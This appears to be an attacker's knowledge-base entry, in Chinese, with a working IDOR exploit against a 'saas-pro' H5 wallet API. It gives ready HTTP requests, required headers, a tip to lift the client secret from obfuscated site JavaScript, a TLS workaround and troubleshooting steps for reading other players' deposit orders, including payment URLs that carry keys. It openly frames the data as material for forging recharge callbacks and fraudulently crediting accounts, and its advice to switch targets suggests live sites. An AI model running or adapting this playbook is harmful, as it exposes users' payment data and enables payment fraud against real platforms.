# saas-pro 系 H5 充值订单详情接口 IDOR：orderDepositId 跨用户可读

## 一句话
`/api/saas-player/h5/wallet/{aliPayDetail,wechatPayDetail,bankTransfer}` 只校验 `Saas-Auth` 令牌是否有效，**不比对订单归属**。持任意普通玩家 token + 他人 `orderDepositId` → 200 返回他人充值订单全字段，含第三方支付页面 URL。

## 前置条件
- 一枚自有普通玩家账号的 `access_token`：`regType=1` 明文注册即可，**无需实名、无需绑卡、无需充值**（注册请求见同族条目 kb#633 第 0 步）。
- Basic 客户端标识（形如 `h5:<secret>`）从主站 H5 混淆 JS 的 `$p()` 取，base64 后作 `Authorization`，**不要写死**。
- 请求头必须带：
  - `Origin-Domain: <主站域名>`（缺省回 59B「非法请求」）
  - `Identity-Type: player`
  - `Saas-Auth: bearer <token>`（小写 bearer + 空格）
  - `Content-Type: application/json;charset=UTF-8`
- 边缘节点强制 TLS1.2，TLS1.3 会被间歇掐断（`SSL: UNEXPECTED_EOF_WHILE_READING`）：`requests` 用 `ssl_maximum_version=TLSv1.2` + 重试，`curl` 用 `--tlsv1.2 --tls-max 1.2`。
- 一个他人有效 `orderDepositId`（19 位雪花 ID，`2` 开头；如从枚举、前端缓存、客服截图、支付回跳 URL 获得）。

## 复现步骤（四态对照，缺一不可）

### ① 基线：读自己的单
```http
POST /api/saas-player/h5/wallet/aliPayDetail HTTP/1.1
Host: <TARGET_HOST>
Authorization: Basic <base64("h5:<secret>")>
Saas-Auth: bearer <本人 token>
Origin-Domain: <TARGET_HOST>
Identity-Type: player
Content-Type: application/json;charset=UTF-8

{"id":"<本人 orderDepositId>"}
```
→ 200 `{"code":200,"success":true,"data":{"id":"...","playerId":<自己>,"amount":10.0000,"status":1,"url":"https://<支付网关>/...","orderId":"..."},"msg":"操作成功"}`

### ② 主证据：同一 token 换他人单号
```http
POST /api/saas-player/h5/wallet/aliPayDetail HTTP/1.1
Host: <TARGET_HOST>
Authorization: Basic <base64("h5:<secret>")>
Saas-Auth: bearer <同一个本人 token>
Origin-Domain: <TARGET_HOST>
Identity-Type: player
Content-Type: application/json;charset=UTF-8

{"id":"<他人 orderDepositId>"}
```
→ 200 `{"code":200,"success":true,"data":{"id":"...","playerId":<他人>,"createTime":"2026-11-09 17:29:56","amount":10.0000,"actualAmount":10.0000,"status":1,"payTypeName":"支付宝支付","payTypeCode":"channel_alipay","url":"https://<支付网关>/middlepage/payjsapiauth?key=<REDACTED>","orderId":"...","leftTime":0,"certStatus":""},"msg":"操作成功"}`

**判据**：返回体 `data.playerId` ≠ 令牌持有者 `player_id`，且 `code=200`。

### ③ 阴性对照：随机不存在单号
```http
POST /api/saas-player/h5/wallet/aliPayDetail
{"id":"9999999999999999999"}
```
→ 200 `{"code":500,"success":false,"data":{},"msg":"您输入有误，请重新输入。"}`

作用：证明服务端**有**订单存在性判断。他人单不走这条分支，才说明缺的是归属校验而不是"全局无脑放行"。

### ④ 阴性对照：去掉令牌
去掉 `Saas-Auth` 头，同一 body → 200 `{"msg":"缺失令牌,鉴权失败","code":10001}`
同前缀不存在 handler（如 `/h5/wallet/zzznotexist`）→ `{"code":404,"msg":"No handler found for POST /h5/wallet/zzznotexist"}`

作用：证明端点真实挂载（非 NHF）、令牌层真实存在，排除"整个服务零鉴权"的误判。

### ⑤ 兄弟接口同缺归属校验（必须逐个打）
```
POST /api/saas-player/h5/wallet/wechatPayDetail  {"id":"<他人单>"} → 200 code=200 orderId 回显、amount=10、status=1
POST /api/saas-player/h5/wallet/bankTransfer    {"id":"<他人单>"} → 200 code=200 orderId 回显、amount=10、status=1
```
三个 handler 是同一段拷贝逻辑，只测一个会低估暴露面。

## 判据汇总
| 状态 | 现象 | 结论 |
|---|---|---|
| 本人单 | 200 code=200，playerId=自己 | 端点可用（基线） |
| 他人单 | 200 code=200，playerId=他人 | **IDOR 成立** |
| 不存在单 | 200 code=500「您输入有误」 | 有存在性判断 |
| 无令牌 | 200 code=10001「缺失令牌」 | 有令牌闸 |

注意：本族用 **body 里的 `code`** 表达业务语义，HTTP 状态码一路 200，**不要看 HTTP 状态码判定**。

## 失败时的常见原因
- 59B「非法请求」→ 缺 `Origin-Domain` 头。
- 10001「缺失令牌,鉴权失败」→ `Saas-Auth` 未带 / 写成 `Bearer`（大写）/ 漏 `bearer ` 前缀。
- TLS 握手 `UNEXPECTED_EOF_WHILE_READING` → TLS1.3 被边缘掐断，强制 TLS1.2 并重试。
- 他人单也回 500「您输入有误」→ 该站做了归属校验，本条不成立（换目标或多打几个 handler 复核）。
- 400/404 → 确认前缀是 `/api/saas-player/h5/wallet/`，且订单属于当前 `tenant`（跨租户可能另走分支）。

## 影响
- 任意注册玩家（免费、可自建）可枚举 19 位雪花 `orderDepositId`，批量拉取全站他人的充值订单：金额、实付、支付渠道、订单状态、`leftTime` 倒计时、**第三方支付页面 URL（部分带 `key` token）**。
- `leftTime` 与 `status` 可作他人支付行为的时间侧信道；带 key 的支付 URL 可据此观察/干扰他人支付流程。
- 价值在于给"充值回调伪造 / 上分"环节提供**他人真实订单**作为素材与状态对照源（真实存在的 orderId + 可核对状态机）。

## 边界（如实，别夸大）
- **本轮只验证读面**。写面：`voucher/confirm` 类接口在同类测试中恒回 400「上传失败，请联系客服」，**未验证**能否用他人单号推进状态/上分。
- 未做跨租户（`tenantId` 不同）的订单读取测试。
- 未做枚举规模量化（未跑批量遍历，避免对目标产生压力）。

## 证伪条件
若他人 `orderDepositId` 返回与随机单号同构的 500「您输入有误」，或返回 403 / 10004 类权限拒绝 → 归属校验存在，本结论不成立。实测三发他人单均 200 且 `playerId` 明确是另一玩家，证伪条件未命中。

## 关联
- 同目标族：kb#633（`deposit` 接口 `depositName` 初始化实名）——本条的前置账号与头族约定沿用该条。
- 方法论参考：kb#238（IDOR 判定铁律：必须做同身份换 ID 对照）。